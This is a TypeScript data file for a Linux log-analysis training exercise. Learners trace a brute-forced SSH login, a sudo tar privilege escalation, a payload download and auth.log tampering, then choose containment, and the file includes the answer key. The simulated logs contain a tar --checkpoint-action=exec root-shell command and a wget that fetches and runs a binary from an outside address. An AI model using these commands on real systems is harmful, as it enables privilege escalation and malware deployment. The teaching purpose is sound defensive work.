/**
 * linux-log-analysis, rule-1 production task (room review wave 2): "Did They Get In on pw-db-07?".
 * The learner reads auth.log, the systemd journal and auditd records from one database server,
 * proves the brute force succeeded, finds how the account became root and what it fetched, spots
 * the lines removed from auth.log by comparing it with the journal, and then picks the block list
 * and the account action. Replaces linux-logs-q1 (auth.log vs audit.log recall), linux-logs-q3
 * (auid in prose), linux-logs-q4 (log gap in prose) and linux-logs-flag1 (IP copied from la1).
 *
 * Sources: OpenSSH sshd(8) and auth.log message formats; sudo(8) and sudoers(5) logging; Red Hat
 * and Linux Audit documentation (type=SYSCALL / EXECVE, auid survives su and sudo); systemd
 * journalctl(1) (_COMM= and --since/--until filters); GTFOBins entry for tar under sudo
 * (--checkpoint-action=exec); NIST SP 800-61r3 (containment decisions and evidence integrity).
 */
import type { MissionTask } from "../types";

export const LINUX_LOGS_GOT_IN: MissionTask = {
  type: "mission",
  id: "linux-logs-m1",
  heading: "Did They Get In on pw-db-07?",
  mentor: "Arjun Mehta",
  story: "03:20 UTC, 18 November. The SSH alert on pw-db-07, a customer database server, fired at 02:52 and was auto-closed as \"internet noise\". Arjun reopened it because the server's CPU has been pinned since 03:00. \"Don't tell me how many failures there were. Tell me if anyone got in, what they did as root, and whether the file we are reading is still honest. Then tell me what to block.\"",
  objective: "Prove whether the brute force succeeded, reconstruct the root activity from the journal and auditd, find what was removed from auth.log, and choose the containment.",
  artifacts: [
    {
      id: "llm1-auth", title: "pw-db-07: grep -v CRON /var/log/auth.log (Nov 18, 01:00-03:10)", format: "mono",
      body: [
        "Nov 18 01:30:02 pw-db-07 sshd[21950]: Accepted publickey for backupsync from 192.0.2.10 port 38810 ssh2: ED25519 SHA256:Qm4xT0b2a9Lw7cKc1fV3sP8yR6nE5uH2jD0gZ4kXy1A",
        "Nov 18 01:30:02 pw-db-07 sshd[21950]: pam_unix(sshd:session): session opened for user backupsync(uid=1007) by (uid=0)",
        "Nov 18 01:41:17 pw-db-07 sshd[21950]: pam_unix(sshd:session): session closed for user backupsync",
        "Nov 18 02:44:12 pw-db-07 sshd[22601]: Failed password for invalid user oracle from 198.51.100.231 port 40112 ssh2",
        "Nov 18 02:44:15 pw-db-07 sshd[22603]: Failed password for invalid user postgres1 from 198.51.100.231 port 40130 ssh2",
        "Nov 18 02:47:33 pw-db-07 sshd[22655]: Failed password for backupsync from 203.0.113.163 port 50418 ssh2",
        "Nov 18 02:49:02 pw-db-07 sshd[22671]: Failed password for backupsync from 203.0.113.163 port 50702 ssh2",
        "Nov 18 02:50:58 pw-db-07 sshd[22689]: Failed password for backupsync from 203.0.113.163 port 50990 ssh2",
        "Nov 18 02:51:07 pw-db-07 sshd[22694]: Accepted password for backupsync from 203.0.113.163 port 51022 ssh2",
        "Nov 18 02:51:07 pw-db-07 sshd[22694]: pam_unix(sshd:session): session opened for user backupsync(uid=1007) by (uid=0)",
        "Nov 18 03:04:55 pw-db-07 sshd[22694]: pam_unix(sshd:session): session closed for user backupsync",
        "",
        "$ ls -la --time-style=full-iso /var/log/auth.log",
        "-rw-r----- 1 syslog adm 48112 2026-11-18 03:06:18.402115733 +0000 /var/log/auth.log",
      ].join("\n"),
    },
    {
      id: "llm1-jrnl", title: "pw-db-07: journalctl _COMM=sudo --since \"2026-11-18 01:00\" --until \"2026-11-18 03:10\" --no-pager", format: "mono",
      body: [
        "Nov 18 02:53:40 pw-db-07 sudo[22790]: backupsync : TTY=pts/1 ; PWD=/home/backupsync ; USER=root ; COMMAND=/usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash",
        "Nov 18 02:53:40 pw-db-07 sudo[22790]: pam_unix(sudo:session): session opened for user root(uid=0) by backupsync(uid=1007)",
        "Nov 18 03:04:41 pw-db-07 sudo[22790]: pam_unix(sudo:session): session closed for user root",
        "",
        "$ sudo -l -U backupsync",
        "User backupsync may run the following commands on pw-db-07:",
        "    (root) NOPASSWD: /usr/bin/tar",
      ].join("\n"),
    },
    {
      id: "llm1-audit", title: "pw-db-07: ausearch -k exec -ts 11/18/2026 01:00:00 --raw (selected) and /etc/passwd excerpt", format: "mono",
      body: [
        `type=SYSCALL msg=audit(1794964350.218:5310): arch=c000003e syscall=59 success=yes exit=0 ppid=21402 pid=21431 auid=1003 uid=0 gid=0 euid=0 ses=88 tty=pts/0 comm="systemctl" exe="/usr/bin/systemctl" key="exec"`,
        `type=EXECVE msg=audit(1794964350.218:5310): argc=3 a0="systemctl" a1="restart" a2="postgresql"`,
        `type=SYSCALL msg=audit(1794970452.731:5402): arch=c000003e syscall=59 success=yes exit=0 ppid=22795 pid=22811 auid=1007 uid=0 gid=0 euid=0 ses=94 tty=pts/1 comm="wget" exe="/usr/bin/wget" key="exec"`,
        `type=EXECVE msg=audit(1794970452.731:5402): argc=4 a0="wget" a1="-qO" a2="/dev/shm/.k/kswapd0" a3="http://198.51.100.88/k"`,
        `type=SYSCALL msg=audit(1794970531.044:5409): arch=c000003e syscall=59 success=yes exit=0 ppid=22795 pid=22830 auid=1007 uid=0 gid=0 euid=0 ses=94 tty=pts/1 comm="chmod" exe="/usr/bin/chmod" key="exec"`,
        `type=EXECVE msg=audit(1794970531.044:5409): argc=3 a0="chmod" a1="+x" a2="/dev/shm/.k/kswapd0"`,
        `type=SYSCALL msg=audit(1794970562.390:5413): arch=c000003e syscall=59 success=yes exit=0 ppid=22795 pid=22836 auid=1007 uid=0 gid=0 euid=0 ses=94 tty=pts/1 comm="kswapd0" exe="/dev/shm/.k/kswapd0" key="exec"`,
        "",
        "$ grep -E '^(n.kowal|backupsync|postgres):' /etc/passwd",
        "postgres:x:116:122:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash",
        "n.kowal:x:1003:1003:Nadia Kowal (DBA):/home/n.kowal:/bin/bash",
        "backupsync:x:1007:1007:Nightly backup pull:/home/backupsync:/bin/bash",
      ].join("\n"),
    },
    {
      id: "llm1-ctx", title: "Context from the CMDB", format: "text",
      body: [
        "192.0.2.10: bkp-pull-01, Pinewood's backup server. It logs in as backupsync with a key at 01:30 every night.",
        "backupsync: service account for the nightly backup. Password login was supposed to be disabled in 2025; no change record shows it was.",
        "pw-db-07 forwards the systemd journal to the central log store; /var/log/auth.log is written locally by rsyslog.",
      ].join("\n"),
    },
  ],
  steps: [
    {
      kind: "fields", id: "story", xp: 30,
      prompt: "1. In auth.log, decide whether any guessing source got an Accepted line, and for which account and when.\n2. In the journal, read what that account did with sudo, and check sudo -l for why it was allowed.\n3. In auditd, convert the msg=audit(...) epoch to UTC and read what ran as root and under which login (auid).\n4. Compare auth.log with the journal for the same minutes: what does auth.log no longer show?",
      artifactIds: ["llm1-auth", "llm1-jrnl", "llm1-audit", "llm1-ctx"],
      fields: [
        { id: "acct", label: "Account the attacker logged in as", format: "text", placeholder: "user name", accept: ["backupsync"], coach: "Look for an Accepted line whose source also has Failed lines.", traps: [{ value: "oracle", say: "oracle was tried as an invalid user by 198.51.100.231 and never accepted." }, { value: "n.kowal", say: "n.kowal is the DBA; auid 1003 restarted PostgreSQL at 01:12, before any guessing. Follow the account that the guessing source got into." }] },
        { id: "inTime", label: "Time of the successful guess (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["02:51:07"], coach: "Accepted password, not Accepted publickey: the 01:30 key login is the backup server's nightly job." },
        {
          id: "root", label: "How did that account get a root shell?", format: "choice",
          options: [
            "It guessed the root password over SSH",
            "It used its sudo right for tar to start /bin/bash as root",
            "It created a second account with UID 0",
            "It was already root: backupsync has UID 0",
          ],
          accept: ["It used its sudo right for tar to start /bin/bash as root"],
          coach: "Read the sudo COMMAND line in the journal and the sudo -l output together.",
        },
        { id: "payload", label: "File the root shell downloaded and ran (full path)", format: "text", placeholder: "/path/to/file", accept: ["/dev/shm/.k/kswapd0"], coach: "The EXECVE records under auid 1007 name it in wget's arguments and again as the exe that ran." },
        { id: "gone", label: "Earliest event in the journal that is missing from auth.log (UTC)", format: "utc", placeholder: "hh:mm:ss", accept: ["02:53:40"], coach: "On Debian and Ubuntu, sudo also writes to auth.log through rsyslog. Which journal lines have no twin in auth.log? Note the file's modification time too.", traps: [{ value: "03:06", say: "03:06:18 is when auth.log was last written to, after the session closed at 03:04:55. That write is the sign of tampering, not the missing event." }] },
      ],
      hint: "Follow one thread: the source IP to the account, the account to sudo, sudo to auid 1007 in auditd. auid stays 1007 even when euid is 0.",
      where: "The Accepted password line, the sudo COMMAND line in the journal, the EXECVE records with auid=1007, and the auth.log modification time.",
      worked: "203.0.113.163 failed against backupsync three times and got in by password at 02:51:07. backupsync may run tar as root without a password, and at 02:53:40 it used tar's --checkpoint-action=exec to start /bin/bash as root. auditd shows that root shell (auid 1007, euid 0) fetch http://198.51.100.88/k to /dev/shm/.k/kswapd0 at 02:54:12, make it executable and run it at 02:56:02. auth.log has no sudo lines at all, yet the journal holds them, and auth.log was modified at 03:06:18, after the session closed: the attacker deleted the sudo lines, starting with 02:53:40.",
      debrief: "Count failures only to find the source; the verdict comes from the Accepted line. auditd's auid ties every root action back to the login that started it, so sudo does not hide who did it. When the local file and a forwarded or separate copy disagree, trust the copy the attacker could not edit and record the tampering as evidence.",
    },
    {
      kind: "fields", id: "contain", xp: 25,
      prompt: "1. Decide which addresses to block at the edge now: the ones that took part in the intrusion, not the ones that only knocked or belong to you.\n2. Pick the account action that stops the attacker without losing track of the backup job.\n3. Decide what to treat as the record of truth for the rest of the investigation.",
      artifactIds: ["llm1-auth", "llm1-audit", "llm1-ctx"],
      fields: [
        {
          id: "block", label: "Addresses to block now", format: "set", item: "ip", placeholder: "comma separated",
          accept: ["203.0.113.163", "198.51.100.88"],
          coach: "One address logged in; one served the file the root shell downloaded.",
          traps: [
            { value: "192.0.2.10", say: "192.0.2.10 is Pinewood's own backup server logging in with its key, as every night. Blocking it breaks the backups and stops nothing.", item: true },
            { value: "198.51.100.231", say: "198.51.100.231 guessed two invalid user names and never got in. Background scanning: it can go in the scanner list, but it is not part of this intrusion.", item: true },
          ],
        },
        {
          id: "acctAction", label: "Account action", format: "choice",
          options: [
            "Lock backupsync's password, remove its sudo tar rule, keep its key for bkp-pull-01 until the backup job is re-issued, and tell the backup owner",
            "Delete the backupsync account and its home directory now",
            "Change the root password; backupsync never had root",
            "No account change: blocking the address is enough",
          ],
          accept: ["Lock backupsync's password, remove its sudo tar rule, keep its key for bkp-pull-01 until the backup job is re-issued, and tell the backup owner"],
          coach: "The weakness was a password login plus a sudo rule. Deleting the home directory destroys evidence; changing root's password misses the path used.",
        },
        {
          id: "truth", label: "Record of truth for this host from now on", format: "choice",
          options: [
            "Local /var/log/auth.log, since it is the standard file",
            "The forwarded journal and auditd records, with a hash and copy of auth.log kept as tampering evidence",
            "Only what the attacker's shell history shows",
          ],
          accept: ["The forwarded journal and auditd records, with a hash and copy of auth.log kept as tampering evidence"],
          coach: "Which copy could the attacker not edit?",
        },
      ],
      hint: "Block what took part, keep what is yours, and change the two things that let the attacker in and up.",
      where: "The Accepted line, the wget URL in EXECVE, and the CMDB note on 192.0.2.10.",
      worked: "Block 203.0.113.163 (the login) and 198.51.100.88 (the payload server). Leave 192.0.2.10, the backup server, alone. Lock backupsync's password and remove its NOPASSWD tar rule, keep the key until the backup owner re-issues it, and work from the forwarded journal and auditd while you preserve auth.log as evidence of tampering.",
      debrief: "Containment targets the path the attacker used: the source, the payload server, the password login and the sudo rule. Blocking your own backup server or deleting the account trades a quick win for broken operations and lost evidence.",
    },
  ],
};
